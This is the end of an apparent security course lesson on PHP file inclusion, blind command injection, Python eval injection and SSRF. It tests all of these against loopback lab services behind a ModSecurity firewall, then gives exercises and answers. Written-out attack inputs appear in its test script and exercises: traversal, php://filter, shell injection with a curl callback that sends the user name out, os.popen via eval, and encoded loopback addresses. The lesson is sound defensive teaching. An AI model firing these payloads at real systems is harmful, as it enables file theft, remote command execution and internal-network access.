ServerRoot "$PWD/waf"
PidFile "$PWD/waf/httpd.pid"
Listen 127.0.0.1:21010
ServerName waf.lab.test
LoadModule mpm_event_module /usr/lib/apache2/modules/mod_mpm_event.so
LoadModule authz_core_module /usr/lib/apache2/modules/mod_authz_core.so
LoadModule unique_id_module /usr/lib/apache2/modules/mod_unique_id.so
LoadModule proxy_module /usr/lib/apache2/modules/mod_proxy.so
LoadModule proxy_http_module /usr/lib/apache2/modules/mod_proxy_http.so
LoadModule security2_module /usr/lib/apache2/modules/mod_security2.so
ErrorLog "$PWD/waf/error.log"
ProxyPass /help/ http://127.0.0.1:21011/
ProxyPass /diag/ http://127.0.0.1:21014/
ProxyPass /fetch/ http://127.0.0.1:21016/
Include "$PWD/waf/modsecurity.conf"
SecAuditLogFormat JSON
Include /etc/modsecurity/crs/crs-setup.conf
Include /usr/share/modsecurity-crs/rules/*.conf
EOF
# Write waflog.py: one summary per audit log entry, with the ID and message of every rule that matched
cat > waflog.py <<'PY'
"""Summarize a ModSecurity JSON audit log (teaching tool). Usage: python3 waflog.py AUDIT_LOG"""
import json, re, sys
for line in open(sys.argv[1]):
    e = json.loads(line)
    print('%s -> %s' % (e['request']['request_line'][:78], e['response'].get('status')))
    for m in e.get('audit_data', {}).get('messages', []):
        found = re.search(r'\[id "(\d+)"\] \[msg "([^"]*)"\]', m)
        if found and found.group(1) not in ('920350', '949110', '980130'):
            print('    %s %s' % (found.group(1), found.group(2)[:100]))
PY
# Write waf-test.sh: an ordinary request, then this lesson's attacks, to the firewall's port, printing each status code
cat > waf-test.sh <<'SH'
. ./lab.sh
W=http://127.0.0.1:21010
t() { call -o /dev/null -w "%{http_code} $1\n" -G --data-urlencode "$2=$3" "$W$4"; }
t 'help page, ordinary' page pages/welcome.php /help/index.php
t 'LFI, settings file' page ../config/settings.ini /help/index.php
t 'LFI, php://filter' page php://filter/convert.base64-encode/resource=pages/exports.php /help/index.php
t 'LFI, uploaded note' page uploads/note.txt /help/index.php
t 'RFI, remote file' page http://127.0.0.1:21019/remote.txt /help/index.php
t 'ping, sleep' host '127.0.0.1; sleep 3' /diag/api/ping
t 'ping, curl callback' host '127.0.0.1; curl -s "http://127.0.0.1:21019/?u=$(id -un)"' /diag/api/ping
t 'preview, import os' expr "__import__('os').popen('id -un').read()" /diag/api/preview
t 'SSRF, hex address' url http://0x7f000001:21018/ /fetch/api/import
t 'SSRF, mapped IPv6' url 'http://[::ffff:127.0.0.1]:21018/' /fetch/api/import
SH
# Start the found PHP site on 21011 in the background
NS_MODE=found php -S 127.0.0.1:21011 -t site > found-php.log 2>&1 & PHPS=$!
# Start the found diagnostics service
python3 diag_app.py found 21014 & DIAG=$!
# Start the import service in loopback mode
python3 fetch_app.py loopback 21016 & FETCH=$!
# Start Apache as your account with that configuration
/usr/sbin/apache2 -f "$PWD/waf/waf.conf" -k start
# Wait until all four answer
wait_port 21011; wait_port 21014; wait_port 21016; wait_port 21010
# Send the requests through the firewall
bash waf-test.sh
# Stop Apache, then the three services, and wait for them to exit
/usr/sbin/apache2 -f "$PWD/waf/waf.conf" -k stop; kill $PHPS $DIAG $FETCH; wait 2>/dev/null
# Summarize the audit log, leaving out the numeric-host warning and the two score totals
echo '--- audit log:'; python3 waflog.py waf/audit.log
```

```text
200 help page, ordinary
403 LFI, settings file
403 LFI, php://filter
200 LFI, uploaded note
403 RFI, remote file
403 ping, sleep
403 ping, curl callback
403 preview, import os
200 SSRF, hex address
200 SSRF, mapped IPv6
--- audit log:
GET /help/index.php?page=pages%2fwelcome.php HTTP/1.1 -> 200
GET /help/index.php?page=..%2fconfig%2fsettings.ini HTTP/1.1 -> 403
    930110 Path Traversal Attack (/../)
    930110 Path Traversal Attack (/../)
GET /help/index.php?page=php%3a%2f%2ffilter%2fconvert.base64-encode%2fresource -> 403
    933140 PHP Injection Attack: I/O Stream Found
GET /help/index.php?page=uploads%2fnote.txt HTTP/1.1 -> 200
GET /help/index.php?page=http%3a%2f%2f127.0.0.1%3a21019%2fremote.txt HTTP/1.1 -> 403
    931100 Possible Remote File Inclusion (RFI) Attack: URL Parameter using IP Address
GET /diag/api/ping?host=127.0.0.1%3b+sleep+3 HTTP/1.1 -> 403
    932105 Remote Command Execution: Unix Command Injection
    932115 Remote Command Execution: Windows Command Injection
GET /diag/api/ping?host=127.0.0.1%3b+curl+-s+%22http%3a%2f%2f127.0.0.1%3a21019 -> 403
    932100 Remote Command Execution: Unix Command Injection
    932110 Remote Command Execution: Windows Command Injection
    932130 Remote Command Execution: Unix Shell Expression Found
GET /diag/api/preview?expr=__import__%28%27os%27%29.popen%28%27id+-un%27%29.re -> 403
    933160 PHP Injection Attack: High-Risk PHP Function Call Found
GET /fetch/api/import?url=http%3a%2f%2f0x7f000001%3a21018%2f HTTP/1.1 -> 200
GET /fetch/api/import?url=http%3a%2f%2f%5b%3a%3affff%3a127.0.0.1%5d%3a21018%2f -> 200
```

The firewall blocked seven of the nine attacks. (`waflog.py` here leaves out the numeric-host warning 920350 and the two score totals, 949110 and 980130.) Its audit log names the rules: path traversal (930110), a PHP I/O stream (933140), a URL with an IP address in a parameter (931100), and Unix and Windows shell syntax in both ping payloads (the 932 rules). Those are the shapes the Core Rule Set is built for. The Python `eval` payload was caught by 933160 again, the PHP function rule, because `popen` is a PHP name too.

Two attacks passed. `uploads/note.txt` is an ordinary-looking path, so the include that ran uploaded code looked like any help page request. And neither SSRF spelling matched a rule: a URL in a parameter is what the import service exists to receive, and to a rule an address is just digits. Both depend on knowing this application, which folder takes uploads and which addresses are internal, and no generic rule knows that. The firewall slows down the common shapes. The fixes in the code close every one of them.

### Check your understanding

7. The loopback check resolved the name before judging it. Which spellings did that catch that the blocklist missed, and which two still got through?
8. Why does the fixed mode connect to the address it checked rather than to the host name in the URL?
9. The firewall stopped some of this lesson's attacks. Why is that a reason to keep it, and not a reason to leave a flaw unfixed?

## Common mistakes

**Including a file that input names.** Any path or wrapper the input can spell becomes code. Map input to a list of known pages and build the path in the code.

**Relying on `open_basedir` or `allow_url_include` alone.** They stop files outside a tree and remote files, not code inside the tree, such as an upload. Fix the include itself.

**Judging command injection by the response.** Blind injection shows up as time and as outside requests. Test with a delay and a callback, and alert when a web service starts a shell.

**Running user formulas with `eval()`.** An empty globals dictionary still gets the built-ins. Parse the input and allow only the operations the feature needs.

**Checking an address as it was written.** Other spellings, IPv4-mapped addresses and `0.0.0.0` pass string and loopback checks. Resolve, unwrap, require `is_global`, and connect to the address you checked.

## Try it

This exercise takes about 30 minutes. Work in `~/m21lab/include` for every part. Parts 1 and 2 need `site/`, `lab.sh` and `diag_app.py` from the worked examples. If `ls site/index.php site/uploads/note.txt lab.sh diag_app.py` reports `No such file or directory`, rerun the worked examples' blocks in order. Nothing here needs sudo or the network. If a block prints `port 21011 not ready` (or `21014`), or a server reports `Address already in use`, a copy from an interrupted block is still running: stop yours with `pkill -f 'php -S 127.0.0.1:2101'` and `pkill -f diag_app.py`, and run the block again.

**Part 1: open_basedir without the allowlist**

Purpose: see what the safety net catches when the real fix is missing.

Do: run the found `index.php` with `open_basedir` set to the site folder, and ask it for the settings file and the uploaded note.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/include && . ./lab.sh
# Start the found site on 21011 with open_basedir limited to the site folder, its log going to try1-php.log
NS_MODE=found php -d open_basedir="$PWD/site" -S 127.0.0.1:21011 -t site > try1-php.log 2>&1 & S=$!
# Wait until it answers
wait_port 21011
# Ask for the settings file outside the site, then the uploaded note inside it
page 21011 ../config/settings.ini; page 21011 uploads/note.txt
# Stop the server and wait for it to exit
kill $S; wait 2>/dev/null
# Show the first warning it logged, with the date cut off and your home folder shortened to ~
grep -m1 Warning try1-php.log | sed -e "s#$HOME#~#g" -e 's/^\[[^]]*\] //'
```

```text
 [200]
Meeting notes. MARKER: an uploaded note ran as PHP
 [200]
PHP Warning:  include(): open_basedir restriction in effect. File(~/m21lab/include/config/settings.ini) is not within the allowed path(s): (~/m21lab/include/site) in ~/m21lab/include/site/index.php on line 12
```

Expected: an empty page with ` [200]` for the settings file, then `Meeting notes. MARKER: an uploaded note ran as PHP`, then one warning that begins `PHP Warning:  include(): open_basedir restriction in effect.` and names the settings file. What did the safety net stop, and what did it let run?

If it differs: if the settings file comes back as text, the server started without `-d open_basedir`; if the note prints no marker, check that `site/uploads/note.txt` still holds its `<?php` part with `cat`.

**Part 2: A payload with no semicolon**

Purpose: see why filtering one separator doesn't stop command injection.

Do: send the found and fixed ping helpers a host that uses command substitution, `$(sleep 2)`, and no `;` at all.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/include && . ./lab.sh
# Start the found service on 21014 in the background
python3 diag_app.py found 21014 & FOUND=$!
# Start the fixed service on 21015 in the background
python3 diag_app.py fixed 21015 & FIXED=$!
# Wait until both answer
wait_port 21014; wait_port 21015
# For each port, send a host whose command substitution sleeps 2 seconds, printing the answer and the total time
for p in 21014 21015; do echo "--- port $p"; call -G --data-urlencode 'host=127.0.0.1$(sleep 2)' -w ' %{time_total}\n' http://127.0.0.1:$p/api/ping; done
# Stop both and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
```

```text
--- port 21014
{"reachable": true} 2.003811
--- port 21015
{"error": "refused: host must be an IP address"} 0.000947
```

Expected: port 21014 answers `{"reachable": true}` after about 2 seconds, and port 21015 refuses at once with `refused: host must be an IP address`. Which shell feature ran the `sleep` this time, and what would a filter that removes `;` have done about it?

If it differs: if port 21014 answers at once, the shell didn't see `$(...)`; check that the `--data-urlencode` text is in single quotes, so your own shell doesn't run the substitution first.

**Part 3: What the ipaddress module says**

Purpose: check each address property for yourself before you trust one in a filter.

Do: print four properties for six addresses with Python's `ipaddress` module.

**Linux**

```bash
# Work in the lab folder
cd ~/m21lab/include
# For six addresses, print is_loopback, is_private, is_global and the embedded IPv4 address, if any
python3 -c "
import ipaddress
for h in ['127.0.0.1', '::1', '::ffff:127.0.0.1', '0.0.0.0', '169.254.169.254', '8.8.8.8']:
    a = ipaddress.ip_address(h)
    print('%-17s loopback=%-5s private=%-5s global=%-5s mapped=%s' % (h, a.is_loopback, a.is_private, a.is_global, getattr(a, 'ipv4_mapped', None)))"
```

```text
127.0.0.1         loopback=True  private=True  global=False mapped=None
::1               loopback=True  private=True  global=False mapped=None
::ffff:127.0.0.1  loopback=False private=True  global=False mapped=127.0.0.1
0.0.0.0           loopback=False private=True  global=False mapped=None
169.254.169.254   loopback=False private=True  global=False mapped=None
8.8.8.8           loopback=False private=False global=True  mapped=None
```

Expected: six lines; `::ffff:127.0.0.1` shows `loopback=False` with `mapped=127.0.0.1`, and only `8.8.8.8` shows `global=True`. Which property would you base an SSRF check on, and what does this output tell you about testing a filter's building blocks before you trust them?

If it differs: on a newer Python, some of these properties may differ for IPv4-mapped addresses; that is exactly why the fixed check unwraps the address itself instead of depending on the property.

**Part 4: Choose the control**

Purpose: match each attack to the control that actually closes it, and to the evidence it leaves.

Do: write a table with one row for each of six attacks in this lesson: LFI of the settings file, the included upload, RFI, blind command injection, `eval()` code injection and the IPv4-mapped SSRF. Give each row three columns: the fix in the code, a safety net that limits the damage if the fix is missed, and where a defender saw the attack in this lesson's runs.

Expected: six rows, each with a fix that changes the code and a safety net that doesn't. Compare with the model in the answers.

If it differs: if any row's fix is "the WAF", reread the firewall example: two of these six passed it.

## Summary

- PHP's `include` runs whatever file it's given. Input that names the file gives an attacker every file the server can read, the source of its pages through `php://filter`, and code execution through any file they can write, such as an upload.
- `allow_url_include` is off by default and stops remote inclusion. `open_basedir` is a safety net. The fix is a list of known pages that input can only choose from.
- Blind command injection hides its output but not its effects: a delay, a request to the attacker's server and the web service starting a shell.
- `eval()` on input is code injection even with empty globals. Parse the input and allow only the operations the feature needs.
- SSRF address checks fail on spellings: hexadecimal, octal, IPv4-mapped IPv6 and `0.0.0.0` all reached loopback here.
- Resolve the name, unwrap mapped addresses, allow only global addresses, connect to the address you checked, and don't follow redirects; where destinations are known, use an allowlist.
- The firewall blocked the generic attack shapes and passed the two attacks that depended on knowing this app.

### Key terms

- **Local file inclusion (LFI):** A flaw where input chooses a file on the server that the application includes and parses as code, exposing files it never meant to show and running code in any file an attacker can get onto the server.
- **Remote file inclusion (RFI):** A flaw where input makes the server include a file from a URL, so code hosted by the attacker runs on the server.
- **Blind command injection:** Command injection whose output never comes back in the response, confirmed instead by a side effect such as a delay or a request to a server the attacker controls.
- **Code injection:** A flaw where input becomes part of code run by the application's own interpreter, such as a string passed to `eval()`.
- **IPv4-mapped IPv6 address:** An IPv6 address in `::ffff:0:0/96` that stands for the IPv4 address in its last 32 bits, so connecting to it reaches that IPv4 address.

## Check your answers

1. **`include` doesn't care about the name.** It parses any file as PHP; text outside PHP tags is simply output. A settings file has no tags, so all of it came back.
2. **The filter turned the file into Base64 before PHP saw it.** Base64 text contains no `<?php` tag, so nothing ran and the source came back whole. Including `exports.php` directly runs its code, which sets the password variable and prints nothing.
3. **It stopped only the remote file.** The settings file, the `php://filter` read and the uploaded note are all local, and CWE-98 says the same: keeping `allow_url_include` off stops RFI, not LFI.
4. **By side effects the response can't hide.** `sleep 3` made the answer take three seconds, and the injected `curl` made a request the listener logged, carrying the user name. Neither needed the output to come back.
5. **The `ipaddress` check stops it first**, because `127.0.0.1; sleep 3` isn't an IP address. Keep both: the list means no shell ever reads the host, so a value that slips past validation is still one argument to `ping`, and the validation stops values like `-f` that would be read as `ping` options.
6. **Python adds the built-ins.** When the globals dictionary has no `__builtins__`, `eval()` inserts the built-in functions, `__import__` among them, so the expression can import `os` without any name you gave it.
7. **Resolving turned hex and octal into `127.0.0.1`, which the check caught.** `0.0.0.0` (not loopback, but Linux connects it to the local host) and `::ffff:127.0.0.1` (which `is_loopback` didn't call loopback) still got through.
8. **So the address it checked is the address it uses.** If it connected by name, a second DNS lookup could return a different, internal address after the check passed: the DNS rebinding trick from [CSRF and SSRF](21-05_csrf-and-ssrf.md) (Lesson 21.5).
9. **It's a second layer, not the fix.** It stopped seven common attack shapes, which buys time while a flaw is found and fixed, and its audit log is evidence. But two attacks that depended on knowing the app passed it, so the flaw still has to be fixed in code.

**Try it answers.**

1. The real run printed an empty page with ` [200]` for the settings file, then the note's marker, then the `open_basedir restriction in effect` warning naming `~/m21lab/include/config/settings.ini`. **The net held outside the tree and failed inside it.** `open_basedir` refused a file outside the site folder, but the uploaded note sits inside it, so it still ran. That is what the manual means by a safety net that can't be relied on: the fix is the list of pages.
2. The real run printed `{"reachable": true}` from port 21014 after about 2 seconds (curl measured 2.0), and the refusal from 21015 at once. **Command substitution ran it.** `$(sleep 2)` runs inside the shell's own word, so no separator is needed; a filter that removes `;` changes nothing. The shell has many such features (`|`, `&&`, backticks, newlines), which is why the fix removes the shell instead of filtering characters.
3. The real run printed `loopback=False` and `mapped=127.0.0.1` for `::ffff:127.0.0.1`, and `global=True` only for `8.8.8.8`. **`is_global`, after unwrapping.** It allows the one kind of address a public import needs and refuses every other kind, including ones you didn't think to list. The run shows why to test the pieces: a property's name (`is_loopback`) promised more than it checked for one form.
4. **A model table.**

    - LFI of the settings file: fix, page names from a list; net, `open_basedir`; seen in the PHP server log (`page=../config/settings.ini`) and blocked by the firewall (930110).
    - Included upload: fix, page names from a list, and uploads stored outside anything that includes or runs files ([Uploads, traversal and deserialization](21-06_file-handling-flaws.md) (Lesson 21.6)); net, none caught it here; seen only in the server log as an ordinary-looking `page=uploads/note.txt`.
    - RFI: fix, page list; net, `allow_url_include` off; seen as three warnings in the log and, when it worked, a request in the attacker's listener log.
    - Blind command injection: fix, no shell, arguments as a list, IP address validation; net, the service running as a low-privilege account and alerts when it starts a shell; seen in the app's log (the whole payload), in response time, and in the listener's log.
    - `eval()` code injection: fix, a parser that allows only arithmetic; net, low privilege; seen in the app's log, and blocked by the firewall only through a PHP rule.
    - IPv4-mapped SSRF: fix, resolve, unwrap, require `is_global`, connect to the checked address; net, network segmentation so the import service can't reach internal services; seen only in the import service's own records, since the firewall passed it.

## Sources and further reading

Sources and facts checked as of December 3, 2026.

- NIST National Vulnerability Database, [CVE-2024-4577](https://nvd.nist.gov/vuln/detail/CVE-2024-4577), read through the NVD API on December 3, 2026: the description (PHP-CGI on Windows, "Best-Fit" character replacement, options passed to the PHP binary, source disclosure and arbitrary PHP code), published June 9, 2024, CWE-78, scored 9.8 by the PHP project and NVD, fixed in 8.1.29, 8.2.20 and 8.3.8.
- CISA, [Known Exploited Vulnerabilities Catalog](https://www.cisa.gov/known-exploited-vulnerabilities-catalog), catalog version 2026.12.03: CVE-2024-4577 added June 12, 2024, known ransomware campaign use.
- Ubuntu, [CVE-2024-4577](https://ubuntu.com/security/CVE-2024-4577) (accessed December 3, 2026): php8.3 on Ubuntu 24.04 LTS not affected, "a Windows specific issue".
- PHP Manual, [include](https://www.php.net/manual/en/function.include.php) (included files are parsed as PHP, warnings on failure, URL include wrappers), [Filesystem and Streams configuration options](https://www.php.net/manual/en/filesystem.configuration.php) (`allow_url_include` default 0 and deprecated as of PHP 7.4.0; `allow_url_fopen` default 1) and [Description of core php.ini directives](https://www.php.net/manual/en/ini.core.php) (`open_basedir` and its caution).
- MITRE CWE, [CWE-98: Improper Control of Filename for Include/Require Statement in PHP Program](https://cwe.mitre.org/data/definitions/98.html) (RFI and LFI, files holding injected code, `allow_url_include` stops RFI but not LFI) and [CWE-94: Improper Control of Generation of Code](https://cwe.mitre.org/data/definitions/94.html) (the Python `eval()` example).
- Python documentation, [subprocess](https://docs.python.org/3/library/subprocess.html) (security considerations, `shell=True`, a sequence of arguments preferred), [ast](https://docs.python.org/3/library/ast.html) (`parse` with `mode="eval"`, `literal_eval` and its warning) and [ipaddress](https://docs.python.org/3/library/ipaddress.html) (`is_global` and `is_private` follow the embedded address for IPv4-mapped addresses; `ipv4_mapped`).
- OWASP, [A05:2025 Injection](https://top10.owasp.org/2025/A05_2025-Injection/): OS command injection and CWE-78, 94 and 98 among its mapped weaknesses.
- Files of the Ubuntu 24.04 packages `modsecurity-crs` 3.3.5-2 and `libapache2-mod-security2` 2.9.7-1build3, and PHP 8.3.6 (`php8.3-cli` 8.3.6-0ubuntu0.24.04.14), run on December 3, 2026: the rule IDs and messages in the firewall example, and the PHP warnings shown.

---

Previous: [Template, XML and object injection](21-10_template-and-xml-injection.md) (Lesson 21.10)

[Module 21 overview](00_Module_overview.md)

Next: [SQL injection in depth](21-12_sql-injection-in-depth.md) (Lesson 21.12)
